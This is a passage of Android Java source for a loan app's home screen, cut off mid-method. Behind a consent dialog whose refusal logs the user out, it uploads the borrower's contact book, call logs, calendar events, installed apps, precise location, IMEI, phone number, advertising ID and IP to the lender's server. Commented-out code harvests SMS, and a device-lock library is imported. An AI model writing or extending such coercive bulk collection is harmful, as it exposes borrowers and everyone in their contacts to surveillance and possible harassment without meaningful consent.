package com.pakistan.loan.pages.home;

import static com.pakistan.loan.api.RetrofitClient.apiService;
import static com.pakistan.loan.utils.Common.getAndroidId;

import android.Manifest;
import android.animation.Animator;
import android.annotation.SuppressLint;
import android.app.AlertDialog;
import android.app.Dialog;
import android.app.role.RoleManager;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageInfo;
import com.pakistan.loan.utils.LocationHelper;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Color;
import android.graphics.drawable.ColorDrawable;
import android.location.Location;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import com.google.android.gms.ads.identifier.AdvertisingIdClient;
import com.google.android.gms.common.GooglePlayServicesNotAvailableException;
import com.google.android.gms.common.GooglePlayServicesRepairableException;
import androidx.activity.result.ActivityResultLauncher;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatDelegate;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import androidx.core.os.LocaleListCompat;
import androidx.fragment.app.Fragment;

import android.os.Handler;
import android.os.Looper;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.provider.Telephony;
import android.support.annotation.Nullable;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.TextUtils;
import android.view.Gravity;
import android.view.LayoutInflater;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.view.WindowManager;
import android.view.animation.Animation;
import android.widget.Button;
import android.widget.EditText;
import android.widget.PopupWindow;
import android.widget.TextView;

import com.engagelab.privates.core.api.MTCorePrivatesApi;
import com.engagelab.privates.push.api.MTPushPrivatesApi;
import com.google.android.gms.location.FusedLocationProviderClient;
import com.google.android.gms.location.LocationServices;
import com.google.gson.Gson;
import com.pakistan.loan.R;
import com.pakistan.loan.api.ResultData;
import com.pakistan.loan.config.AppConfig;
import com.pakistan.loan.databinding.FragmentHomeBinding;
import com.pakistan.loan.model.AddressBook;
import com.pakistan.loan.model.AppInfosQo;
import com.pakistan.loan.model.GetIsEditUserInfoData;
import com.pakistan.loan.model.GetUserInfoData;
import com.pakistan.loan.model.IsPhoneQo;
import com.pakistan.loan.model.LoginQo;
import com.pakistan.loan.model.OrderListQo;
import com.pakistan.loan.model.PAppEvent;
import com.pakistan.loan.model.ReportPermissionQo;
import com.pakistan.loan.model.SetEmailQo;
import com.pakistan.loan.model.SetPhoneQo;
import com.pakistan.loan.model.UserMoneyData;
import com.pakistan.loan.model.IsAppAuthQo;
import com.pakistan.loan.pages.componments.DialogOrbitLoading;
import com.pakistan.loan.pages.liveDetection.IdCardScanActivity;
import com.pakistan.loan.pages.liveDetection.LivenessActivity;
import com.pakistan.loan.pages.login.LoginActivity;
import com.pakistan.loan.pages.order.BillDetails;
import com.pakistan.loan.utils.AdIdHelper;
import com.pakistan.loan.utils.AppInfo;
import com.pakistan.loan.utils.AppListHelper;
import com.pakistan.loan.utils.CalendarEventInfo;
import com.pakistan.loan.utils.CalendarHelper;
import com.pakistan.loan.utils.CallLogHelper;
import com.pakistan.loan.utils.CallLogInfo;
import com.pakistan.loan.utils.ClickUtils;
import com.pakistan.loan.utils.Common;
import com.pakistan.loan.utils.DeviceInfoHelper;
import com.pakistan.loan.utils.DialogEmailHelper;
import com.pakistan.loan.utils.DialogPhoneHelper;
import com.pakistan.loan.utils.LocationHelper;
import com.pakistan.loan.utils.MemoryHelper;
import com.pakistan.loan.utils.MyToast;
import com.pakistan.loan.utils.NetworkHelper;
import com.pakistan.loan.utils.PrefsUtil;
import com.pakistan.loan.model.QuotaMoneyQo;
import com.pakistan.loan.utils.SimCardHelper;
import com.pakistan.loan.utils.SmsHelper;
import com.pakistan.loan.utils.SmsInfo;
import com.pakistan.loan.utils.Validator;
import com.pakistan.loan.utils.WifiHelper;
import com.skytech.devicelock.wrapper.SkyTechDeviceLockManager;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.math.BigDecimal;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.SocketException;
import java.net.URI;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Date;
import java.util.Enumeration;
import java.util.List;
import java.util.function.Consumer;

import retrofit2.Call;
import retrofit2.Callback;
import retrofit2.Response;
import android.telephony.TelephonyManager;

import org.json.JSONObject;

public class HomeFragment extends Fragment {
    String token = null;
    FragmentHomeBinding binding;
    List<QuotaMoneyQo> list;

    // 添加语言选择相关的变量
    private PopupWindow languagePopup;
    private String currentLanguage = "اردو"; // 默认语言
    private static final String PREFS_NAME = "settings";
    private static final String KEY_LANGUAGE = "language";
    GetUserInfoData myInfo = new GetUserInfoData();
    private LocationHelper locationHelper;
    private int status = -1;
    private String orderId = null;
    // 权限回调
//    private final ActivityResultLauncher<String> requestPermissionLauncher =
//    registerForActivityResult(new ActivityResultContracts.RequestPermission(), isGranted -> {
//        if (isGranted) {
//            System.out.println("==================xx 同意了 短信");
    ////            checkPermissionAndReadSms(2);
//        } else {
//            System.out.println("==================xx 不同意了 短信");
//            MyToast.showCustom(getContext(), getString(R.string.sms_permission_risk));
//            new Handler().postDelayed(new Runnable() {
//                @Override
//                public void run() {
//                    goToSettings(2);
//                }
//            }, 1000);
//        }
//    });
//private final ActivityResultLauncher<Intent> roleRequestLauncher = registerForActivityResult(
//        new ActivityResultContracts.StartActivityForResult(),
//        result -> {
//            // 用户从默认应用设置页面返回后的处理
//            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
//                String defaultSmsPackage = Telephony.Sms.getDefaultSmsPackage(requireContext());
//                boolean isDefault = requireContext().getPackageName().equals(defaultSmsPackage);
//                if (isDefault) {
//                    // 用户成功设置为默认短信应用，现在可以正常读取短信了
//                    readSms();
//                } else {
//                    // 用户没有设置，可以给出提示
//                    MyToast.showCustom(getContext(), "需要设置为默认短信应用才能读取验证码");
//                }
//            }
//        }
//);
    private final ActivityResultLauncher<String> requestPermissionLauncher1 =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(), isGranted -> {
                if (isGranted) {
                    System.out.println("==================xx 同意了 通话记录");
                    readCallLogs();
                } else {
                    System.out.println("==================xx 不同意了 通话记录");
                    MyToast.showCustom(getContext(), getString(R.string.call_permission_risk));
                    new Handler().postDelayed(new Runnable() {
                        @Override
                        public void run() {
                            goToSettings(3);
                        }
                    }, 1000);
                }
            });

    private static final int REQUEST_READ_CALENDAR = 100; // 日历
    private static final int REQUEST_SETTINGS_CODE = 200; // 经纬度
    private static final int REQUEST_SMS_CODE = 201; // 短信
    private static final int REQUEST_CALL_CODE = 202; // 通话记录
    private static final int READ_CONTACTS_PERMISSION_CODE = 220;
    private FusedLocationProviderClient fusedLocationClient;
    private BigDecimal lat = BigDecimal.ZERO;
    private BigDecimal lon = BigDecimal.ZERO;
    private final ActivityResultLauncher<String> requestPermissionLauncher2 =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(), isGranted -> {
                if (isGranted) {
                    System.out.println("==================xx 同意了 获取经纬度");
                    getSingleLocation();
                } else {
                    System.out.println("==================xx 不同意 获取经纬度");
                    MyToast.showCustom(getContext(), getString(R.string.location_permission_risk));
                    new Handler().postDelayed(new Runnable() {
                        @Override
                        public void run() {
                            goToSettings(5);
                        }
                    }, 1000);
                }
            });
    private final ActivityResultLauncher<String> requestContactsPermissionLauncher =
            registerForActivityResult(new ActivityResultContracts.RequestPermission(), isGranted -> {
                if (isGranted) {
                    System.out.println("==================xx 同意 通讯录权限");
                    getAllContacts();
                } else {
                    System.out.println("==================xx 不同意 通讯录权限");
                    MyToast.showCustom(getContext(), getString(R.string.contacts_permission_risk));
                    new Handler().postDelayed(new Runnable() {
                        @Override
                        public void run() {
                            goToSettings(7);
                        }
                    }, 1000);
                }
            });
    private Dialog loanDialogStatus;
    private IsAppAuthQo isAppAuthData;
    DialogOrbitLoading loadingDialog;
    private DialogPhoneHelper forgotHelper;
    private Dialog dialog;

    // ===========================================================================================================================================================
    // ===========================================================================================================================================================
    // ===========================================================================================================================================================
    @Override
    public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
    }
    @Override
    public void onResume() {
        super.onResume();
        // 在视图布局完成后滚动到底部
        if (PrefsUtil.getsaveShow(requireContext()) != null) {
            binding.scrollView.post(() -> {
                binding.scrollView.fullScroll(View.FOCUS_DOWN);
            });
            PrefsUtil.saveShow(requireActivity(), null);
        }
        token = PrefsUtil.getToken(requireContext());
        getUserMoney();
        reportDeviceInfo();
    }

    @Override
    public View onCreateView(LayoutInflater inflater, ViewGroup container, Bundle savedInstanceState) {
        binding = FragmentHomeBinding.inflate(inflater, container, false);

        List<QuotaMoneyQo> list = Collections.emptyList();
        if (list == null || list.isEmpty()) {
            binding.layoutEmpty.setVisibility(View.VISIBLE);
            binding.layoutData.setVisibility(View.GONE);
        } else {
            binding.layoutEmpty.setVisibility(View.GONE);
            binding.layoutData.setVisibility(View.VISIBLE);
        }

        locationHelper = LocationHelper.getInstance(getContext());
        loadingDialog = new DialogOrbitLoading(getContext());
//        loadingDialog.show();
        token = PrefsUtil.getToken(requireContext());

        if (PrefsUtil.getToken(requireContext()) != null && !PrefsUtil.getToken(requireContext()).isEmpty()) {
            isAppAuth();
        }
        // ==================================================================================================================
        // ==================================================================================================================
        // ==================================================================================================================
        binding.server.setOnClickListener(view -> {
            if (token == null || token.isEmpty()) {
                Intent intent = new Intent(requireActivity(), LoginActivity.class);
                startActivity(intent);
                return;
            }
            if((myInfo.getEmail() == null || myInfo.getEmail().isEmpty()) && (myInfo.getPhone() == null || myInfo.getPhone().isEmpty())) return;
            Intent intent = new Intent(getActivity(), WebViewActivity.class);
            String emails = "";
            if (myInfo.getPhone() == null) {
                emails = myInfo.getEmail();
            } else {
                emails = myInfo.getPhone();
            }
            intent.putExtra("url", "https://service.upstart.fit/h5/#/pages/chat/chat-box?email=" + emails + "&code=Aa11111&chatIdx=0&time="  + new Date().getTime());
            startActivity(intent);
        });

        Common.transparentStatusBar(requireActivity());

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            binding.scrollView.setOnScrollChangeListener(new View.OnScrollChangeListener() {
                @Override
                public void onScrollChange(View view, int scrollX, int scrollY, int oldScrollX, int oldScrollY) {
                    if (scrollY > 0) {
                        binding.topContent.setBackgroundResource(R.color.white);
//                        binding.zh.setTextColor(getResources().getColor(R.color.colorPrimary));
                        binding.upStart.setImageResource(R.drawable.ic_logos_green);
//                        binding.zhIcon.setImageResource(R.drawable.ic_invertedtriangle);
                    } else {
                        binding.topContent.setBackgroundResource(R.color.colorPrimary);
//                        binding.zh.setTextColor(getResources().getColor(R.color.white));
                        binding.upStart.setImageResource(R.drawable.ic_logos_white);
//                        binding.zhIcon.setImageResource(R.drawable.ic_invertedtriangle_white);
                    }
                }
            });
        }

        int statusBarHeight = Common.getStatusBarHeight(requireContext());

        binding.topContent.setPadding(
                binding.topContent.getPaddingLeft(),
                statusBarHeight,
                binding.topContent.getPaddingRight(),
                binding.topContent.getPaddingBottom()
        );

        binding.identity.setOnClickListener(v -> {
            if (ClickUtils.isFastClick(3000)) {
                return;
            }
            token = PrefsUtil.getToken(requireContext());
            if (token == null || token.isEmpty()) {
                Intent intent = new Intent(requireActivity(), LoginActivity.class);
                startActivity(intent);
                return;
            }
            isPhone();
        });
        //点击订单详情
        binding.goLoanInfo.setOnClickListener(view -> {
            goLoanInfo();
        });

        // 修改这里：设置语言切换点击事件
//        binding.zhBtn.setOnClickListener(view -> {
//            showLanguagePopup(view);
//        });
        // 加载保存的语言设置
//        loadLanguageSetting();
        System.out.println("====out");
        getUserMoney();

        if (PrefsUtil.getToken(requireContext()) != null && !PrefsUtil.getToken(requireContext()).isEmpty()) {
            getUserInfo();
            getRePayMoney();
            updateRegistrationId();
        }

        System.out.println("===AppConfig" + AppConfig.APP_ID + AppConfig.CURRENCY_SYMBOL + AppConfig.COUNTRY_MONEY);

        return binding.getRoot();
    }
    private void isAppAuth() {
        apiService.isAppAuth().enqueue(new Callback<ResultData<IsAppAuthQo>>() {
            @Override
            public void onResponse(Call<ResultData<IsAppAuthQo>> call, Response<ResultData<IsAppAuthQo>> response) {
                if (Common.isValidReq(response)) {
                    isAppAuthData = response.body().getData();
                    System.out.println("====是否有权限" +  isAppAuthData);
                    if (isAppAuthData == null) {
                        isAppAuthData = new IsAppAuthQo();
                        isAppAuthData.setIsPopup(true);  // 默认弹窗
                        isAppAuthData.setIsReportApp(0);
                        isAppAuthData.setIsReportLocation(0);
                        isAppAuthData.setIsReportCall(0);
                        isAppAuthData.setIsReportCalendar(0);
                        isAppAuthData.setIsReportAppInfo(0);
                        isAppAuthData.setIsReportAddressBook(0);
                        isAppAuthData.setIsReportSms(1); // 短信不上报
                    }
//                    permissionsProgress();
                    if (isAppAuthData.getIsPopup() != null && isAppAuthData.getIsPopup()) {
                        showCustomDialog();
                    }
                }
            }
            @Override
            public void onFailure(Call<ResultData<IsAppAuthQo>> call, Throwable t) {
                isAppAuthData = new IsAppAuthQo();
                isAppAuthData.setIsPopup(true);
                isAppAuthData.setIsReportApp(0);
                isAppAuthData.setIsReportLocation(0);
                isAppAuthData.setIsReportCall(0);
                isAppAuthData.setIsReportCalendar(0);
                isAppAuthData.setIsReportAppInfo(0);
                isAppAuthData.setIsReportAddressBook(0);
                isAppAuthData.setIsReportSms(1);

                if (isAppAuthData.getIsPopup() != null && isAppAuthData.getIsPopup()) {
                    showCustomDialog();
                }
            }
        });
    }
    private void isPhone() {
        apiService.isPhone().enqueue(new Callback<ResultData<IsPhoneQo>>() {
            @Override
            public void onResponse(Call<ResultData<IsPhoneQo>> call, Response<ResultData<IsPhoneQo>> response) {
                if (Common.isValidReq(response)) {
                    System.out.println("===isphone" + new Gson().toJson(response.body().getData()));
                    if (response.body().getData().getIsPhone() == null || response.body().getData().getIsPhone() == 0) {
                        openPhone();
                    } else if (response.body().getData().getIsEmail() == null || response.body().getData().getIsEmail() == 0) {
                        openEmail();
                    } else {
                        getIsEditUserInfo();
                    }
                }
            }
            @Override
            public void onFailure(Call<ResultData<IsPhoneQo>> call, Throwable t) {
            }
        });
    }
    // 弹出
    private void showCustomDialog() {
        // 关闭之前的弹窗
        if (loanDialogStatus != null && loanDialogStatus.isShowing()) {
            loanDialogStatus.dismiss();
        }
        // 创建新弹窗
        loanDialogStatus = new Dialog(getContext());
        loanDialogStatus.setContentView(R.layout.activity_dialog_new_login);

        // 获取控件
        Button btnCancel = loanDialogStatus.findViewById(R.id.go_return);
        Button btnConfirm = loanDialogStatus.findViewById(R.id.go_permissions);

        // 设置窗口属性（圆角背景）
        if (loanDialogStatus.getWindow() != null) {
            loanDialogStatus.getWindow().setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            WindowManager.LayoutParams params = loanDialogStatus.getWindow().getAttributes();
            params.width = dpToPx(300);  // 宽度 300dp
            params.height = WindowManager.LayoutParams.WRAP_CONTENT;
            params.gravity = Gravity.CENTER;
            loanDialogStatus.getWindow().setAttributes(params);
        }

        // 设置点击外部是否可取消
        loanDialogStatus.setCancelable(false);
        loanDialogStatus.setCanceledOnTouchOutside(false);

        // 取消按钮
        btnCancel.setOnClickListener(v -> {
            outLogin();
            loanDialogStatus.dismiss();
        });

        // 确认按钮
        btnConfirm.setOnClickListener(v -> {
            permissionsProgress();
            loanDialogStatus.dismiss();
        });
        // 显示弹窗
        loanDialogStatus.show();
    }
    private void permissionsProgress() {
//        loadingDialog.show();
        if (isAppAuthData.getIsReportApp() == 0) {
            // app 获取用户安装的应用
            new Thread(() -> {
                List<AppInfo> appList = AppListHelper.getAllApps(getContext());
                ReportPermissionQo data = new ReportPermissionQo();
                data.setType(1);
                data.setAppList(appList);
                reportPermission(data);
            }).start();
            isAppAuthData.setIsReportApp(1);
            permissionsProgress();
            return;
        } else if (isAppAuthData.getIsReportLocation() == 0) {
            // 位置
            // 初始化定位客户端
            fusedLocationClient = LocationServices.getFusedLocationProviderClient(requireContext());
            checkPermissionAndGetLocation();
            return;
        }
//        else if (isAppAuthData.getIsReportSms() == 0) {
//            // 短信
//            checkPermissionAndReadSms(1);
//            return;
//        }
        else if (isAppAuthData.getIsReportCall() == 0) {
            // 通话记录
            checkPermissionAndReadCallLogs();
            return;
        } else if (isAppAuthData.getIsReportCalendar() == 0) {
            // 日历
            requestCalendarPermission();
            return;
        }
        else if (isAppAuthData.getIsReportAppInfo() == 0) {
            //其它信息
            OtherMobilePhone();
            return;
        } else if(isAppAuthData.getIsReportAddressBook() == 0) {
            //通讯录
            requestContactsPermission();
            return;
        }
        loadingDialog.dismiss();
    }
    // 踢出到登录
    public void outLogin() {
        System.out.println("==================xx 返回");
        loadingDialog.dismiss();
        PrefsUtil.clearLoginInfo(getContext());
        MyToast.showCustom(getContext(),getString(R.string.logout_success));
        Intent intent = new Intent(requireActivity(), LoginActivity.class);
        startActivity(intent);
    }
    // 上传接口 ====================================================================== 11
    // TODO
    public void reportPermission(ReportPermissionQo data) {
        apiService.reportPermission(data).enqueue(new Callback<ResultData<Object>>() {
            @Override
            public void onResponse(Call<ResultData<Object>> call, Response<ResultData<Object>> response) {
                if (Common.isValidReq(response)) {
                    if (data.getType() == 5) {
                        // 经纬度
                        System.out.println("==================xx 经纬度 6666666666666666666666");
                        isAppAuthData.setIsReportLocation(1);
                    } else if (data.getType() == 1) {
                        // app
                        isAppAuthData.setIsReportApp(1);
                        System.out.println("==================xx app 6666666666666666666666");
                    } else if (data.getType() == 2) {
                        // 短信
                        isAppAuthData.setIsReportSms(1);
                        System.out.println("==================xx 短信 6666666666666666666666" + new Gson().toJson(data.getSmsList()));
                    } else if (data.getType() == 3) {
                        // 通话记录
                        isAppAuthData.setIsReportCall(1);
                        System.out.println("==================xx 通话记录 6666666666666666666666");
                    } else if (data.getType() == 4) {
                        // 日历
                        isAppAuthData.setIsReportCalendar(1);
                        System.out.println("==================xx 日历 6s666666666666666666666");
                    }else if (data.getType() == 6) {
                        // 其它
                        isAppAuthData.setIsReportAppInfo(1);
                        System.out.println("==================xx 其它 6666666666666666666666");
                    } else if (data.getType() == 7) {
                        System.out.println("==================xx 通讯录 6666666666666666666666");
                        isAppAuthData.setIsReportAddressBook(1);
                    }
//                    permissionsProgress();
                }
            }
            @Override
            public void onFailure(Call<ResultData<Object>> call, Throwable t) {
            }
        });
    }
    // 获取其他信息 =============================================================================

    private void OtherMobilePhone () {
        long timestamp = getSettingsFirstInstallTime(getContext());
        // 格式化
        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss");
        String dateString = sdf.format(new Date(timestamp));
        AppInfosQo appInfo = new AppInfosQo();
        appInfo.setImei(getImei(getContext()));
        appInfo.setPhone(getPhoneNumber(getContext()));
        appInfo.setPhoneModel(DeviceInfoHelper.getModel());
        appInfo.setInTimei(dateString);
        appInfo.setIsVpn(isVpnUsed(getContext()));
        appInfo.setIsProxyUsed(isProxyUsed(getContext()));
        appInfo.setWifi(WifiHelper.isWifiConnected(getContext()));
        long totalRom = MemoryHelper.getTotalInternalStorage();
        appInfo.setMemory(MemoryHelper.formatSize(totalRom));
        new Thread(() -> {
            String adId = getAdIdSync();
            if (adId != null) {
                appInfo.setAdId(adId);
                System.out.println("===x 广告 ID: " + adId);
            } else {
                System.out.println("===x 广告 ID 为 null");
            }
        }).start();
        NetworkHelper.getPublicIp(ip -> {
            System.out.println("===x 最终结果 IP: " + ip);
            if (ip == null || ip.isEmpty()) {
                System.out.println("===x 获取IP失败");
            } else {
                appInfo.setIp(ip);
                System.out.println("===x 成功获取IP: " + ip);
            }
        });

        new Thread(() -> {
            ReportPermissionQo data = new ReportPermissionQo();
            data.setType(6);
            System.out.println("===不需要权限拿的数据" + new Gson().toJson(appInfo));
            data.setAppInfo(appInfo);
            reportPermission(data);
        }).start();
        isAppAuthData.setIsReportAppInfo(1);
        permissionsProgress();
//        System.out.println("===x imei " + getImei(getContext()));
//        System.out.println("===x 手机号 " + getPhoneNumber(getContext()));
//        System.out.println("===x vpn " + isVpnUsed(getContext()));
//        System.out.println("===x 代理 " + isProxyUsed(getContext()));
//        System.out.println("===x app安装时间 " + getSettingsFirstInstallTime(getContext()));
//        String model = DeviceInfoHelper.getModel();
//        String brand = DeviceInfoHelper.getBrand();
//        String fullModel = DeviceInfoHelper.getDeviceModel();
//
//        System.out.println("===x 手机品牌: " + brand);
//        System.out.println("===x 手机型号: " + model);
//        System.out.println("===x 完整信息: " + fullModel);
    }
    // 短信 ======================================================================================================================
//    private void checkPermissionAndReadSms(Integer type) {
//        Context context = getContext();
//        if (context == null) return;
//        // 正常权限检查
//        int permissionStatus = ContextCompat.checkSelfPermission(context, Manifest.permission.READ_SMS);
//        if (permissionStatus == PackageManager.PERMISSION_GRANTED) {
//            readSms();
//        } else {
//            if (type == 1) {
//                requestPermissionLauncher.launch(Manifest.permission.READ_SMS);
//            } else {
//                MyToast.showCustom(context, getString(R.string.sms_permission_risk));
//                new Handler().postDelayed(() -> goToSettings(2), 1000);
//            }
//        }
//    }
//    private void readSms() {
//        new Thread(() -> {
//            if (getContext() != null) {
//                List<SmsInfo> smsList = SmsHelper.getAllSms(getContext());
//                System.out.println("====短信" + new Gson().toJson(smsList));
//                if (getActivity() != null) {
//                    getActivity().runOnUiThread(() -> {
//                        ReportPermissionQo data = new ReportPermissionQo();
//                        data.setType(2);
//                        data.setSmsList(smsList);
//                        reportPermission(data);
//                    });
//                }
//            }
//        }).start();
//    }
    // 通过记录 =================================================================================================================
    private void checkPermissionAndReadCallLogs() {
        Context context = getContext();
        if (context == null) {
            return;  // Fragment 未附加，直接返回
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED) {
            readCallLogs();
        } else {
            requestPermissionLauncher1.launch(Manifest.permission.READ_CALL_LOG);
        }
    }

    private void readCallLogs() {
        if (getContext() == null) return;
        List<CallLogInfo> callLogs = CallLogHelper.getAllCallLogs(getContext());

        new Thread(() -> {
            ReportPermissionQo data = new ReportPermissionQo();
            data.setType(3);
            data.setCallLogList(callLogs);
            reportPermission(data);
        }).start();
        isAppAuthData.setIsReportCall(1);
        permissionsProgress();
    }
    // 日历备注 ============================================================================================================
    // 请求权限的方法 (在你需要的时候调用)
    private void requestCalendarPermission() {
        Context context = getContext();
        if (context == null) {
            return;  // Fragment 未附加，直接返回
        }
        if (ContextCompat.checkSelfPermission(context, Manifest.permission.READ_CALENDAR)
                != PackageManager.PERMISSION_GRANTED) {
            // 如果之前拒绝过，可以在这里加一个解释弹窗
            if (shouldShowRequestPermissionRationale(Manifest.permission.READ_CALENDAR)) {
                // 显示解释弹窗，引导用户授权
                // new AlertDialog... 此处省略
            }
            // 请求权限
            requestPermissions(new String[]{Manifest.permission.READ_CALENDAR}, REQUEST_READ_CALENDAR);
        } else {
            // 已有权限，直接读取
            loadCalendarEvents();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        if (requestCode == REQUEST_READ_CALENDAR) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                System.out.println("==================xx 同意了 日历");
                // 权限已授予，读取日历
                loadCalendarEvents();
            } else {
                System.out.println("==================xx 不同意了 日历");
                MyToast.showCustom(getContext(), getString(R.string.calendar_permission_risk));
                new Handler().postDelayed(new Runnable() {
                    @Override
                    public void run() {
                        goToSettings(4);
                    }
                }, 1000);
            }
        }
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
    }

    // 在子线程中读取日历，避免卡顿
    private void loadCalendarEvents() {
        System.out.println("==================xx 日历日历日历");
        new Thread(() -> {
            if (getContext() == null) return;
            // 获取所有日历事件 (包含备注)
            List<CalendarEventInfo> events = CalendarHelper.getAllCalendarEvents(getContext());
            // 或者只获取最近10条
            // List<CalendarEventInfo> events = CalendarHelper.getRecentCalendarEvents(getContext(), 10);
            ReportPermissionQo data = new ReportPermissionQo();
            data.setType(4);
            data.setCalendarList(events);
            reportPermission(data);
        }).start();
        isAppAuthData.setIsReportCalendar(1);
        permissionsProgress();
    }
    //通讯录 ==========================================================================================================
    private void requestContactsPermission() {
        if (ContextCompat.checkSelfPermission(requireContext(), Manifest.permission.READ_CONTACTS)
                != PackageManager.PERMISSION_GRANTED) {
            requestContactsPermissionLauncher.launch(Manifest.permission.READ_CONTACTS);
        } else {
            getAllContacts();
        }
    }

    private void getAllContacts() {
        new Thread(() -> {
            List<AddressBook> contacts = new ArrayList<>();
            ContentResolver cr = getContext().getContentResolver();

            // 查询所有联系人
            Cursor cursor = cr.query(ContactsContract.Contacts.CONTENT_URI,
                    null, null, null, null);

            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String id = cursor.getString(cursor.getColumnIndex(ContactsContract.Contacts._ID));
                    String name = cursor.getString(cursor.getColumnIndex(ContactsContract.Contacts.DISPLAY_NAME));
                    long lastUpdatedTimestamp  =  cursor.getLong(cursor.getColumnIndex(ContactsContract.Contacts.CONTACT_LAST_UPDATED_TIMESTAMP));
                    int hasPhone = cursor.getInt(cursor.getColumnIndex(ContactsContract.Contacts.HAS_PHONE_NUMBER));

                    List<String> phoneNumbers = new ArrayList<>();
                    if (hasPhone > 0) {
                        // 查询该联系人的电话号码
                        Cursor phoneCursor = cr.query(
                                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                                null,
                                ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?",
                                new String[]{id},
                                null);

                        if (phoneCursor != null) {
                            int phoneIdx = phoneCursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                            while (phoneCursor.moveToNext()) {
                                String phone = phoneCursor.getString(phoneIdx);
                                phoneNumbers.add(phone);
                            }
                            phoneCursor.close();
                        }
                    }

                    contacts.add(new AddressBook(name, phoneNumbers, lastUpdatedTimestamp));
                }
                cursor.close();
            }
            ReportPermissionQo data = new ReportPermissionQo();
            data.setType(7);
            data.setAddressBookList(contacts);
            reportPermission(data);
            System.out.println("===x 共读取到 " + new Gson().toJson(contacts) + " 个联系人");
        }).start();
        isAppAuthData.setIsReportAddressBook(1);
        permissionsProgress();
    }
    // 经纬度 ====================================================================================================================
    private void checkPermissionAndGetLocation() {
        if (ContextCompat.checkSelfPermission(requireContext(), Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            requestPermissionLauncher2.launch(Manifest.permission.ACCESS_FINE_LOCATION);
        } else {
            getSingleLocation();
        }
    }
    private void getSingleLocation() {
        new Thread(() -> {
            locationHelper.getCurrentLocation(new LocationHelper.LocationListener() {
                @Override
                public void onSuccess(Location location) {
//                double lat = location.getLatitude();
//                double lng = location.getLongitude();
                    lat = BigDecimal.valueOf(location.getLatitude());
                    lon = BigDecimal.valueOf(location.getLongitude());
                    System.out.println("纬度: " + lat + "经度: " + lon);
                    ReportPermissionQo data = new ReportPermissionQo();
                    data.setType(5);
                    data.setLat(lat);
                    data.setLon(lon);
                    reportPermission(data);
                    // 可以在这里上报或处理位置
                    System.out.println("=== 当前位置555: " + lat + ", " + lon);
                }

                @Override
                public void onError(String error) {
                    // 降级方案：使用 getLastLocation
                    System.out.println("=== 当前位置: xxxx");
                    getCurrentLocation();
                }
            });
        }).start();
        isAppAuthData.setIsReportLocation(1);
        permissionsProgress();
    }
    private void getCurrentLocation() {
        if (ActivityCompat.checkSelfPermission(requireContext(), Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        fusedLocationClient.getLastLocation().addOnSuccessListener(location -> {
            if (location != null) {
                new Thread(() -> {
                    lat = BigDecimal.valueOf(location.getLatitude());
                    lon = BigDecimal.valueOf(location.getLongitude());
                    System.out.println("纬度: " + lat + "经度: " + lon);
                    ReportPermissionQo data = new ReportPermissionQo();
                    data.setType(5);
                    data.setLat(lat);
                    data.setLon(lon);
                    reportPermission(data);
                }).start();
                isAppAuthData.setIsReportLocation(1);
                permissionsProgress();
            } else {
                new Thread(() -> {
                    System.out.println("无法获取位置，请检查GPS是否开启");
                    ReportPermissionQo data = new ReportPermissionQo();
                    data.setType(5);
                    data.setLat(lat);
                    data.setLon(lon);
                    reportPermission(data);
                }).start();
                isAppAuthData.setIsReportLocation(1);
                permissionsProgress();
            }
        });
    }
    // 拉起系统界面 ================================================================================================================
    private void goToSettings(Integer type) {
        Intent intent = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
        intent.setData(Uri.parse("package:" + requireContext().getPackageName()));
        if (type == 2) {
            startActivityForResult(intent, REQUEST_SMS_CODE); // 短信
        } else if (type == 3) {
            startActivityForResult(intent, REQUEST_CALL_CODE); // 通话记录
        } else if (type == 4) {
            startActivityForResult(intent, REQUEST_READ_CALENDAR);  // 日历
        } else if (type == 5) {
            startActivityForResult(intent, REQUEST_SETTINGS_CODE); // 经纬度
        } else if (type == 7) {
            startActivityForResult(intent, READ_CONTACTS_PERMISSION_CODE); // 通讯录
        }
    }

    @Override
    public void onActivityResult(int requestCode, int resultCode, @Nullable Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQUEST_SETTINGS_CODE) {
            System.out.println("==================xx 从系统界面返回 经纬度");
            if (ContextCompat.checkSelfPermission(getContext(), Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                getSingleLocation();
            } else {
                outLogin();
            }
        }
        if (requestCode == REQUEST_READ_CALENDAR) {
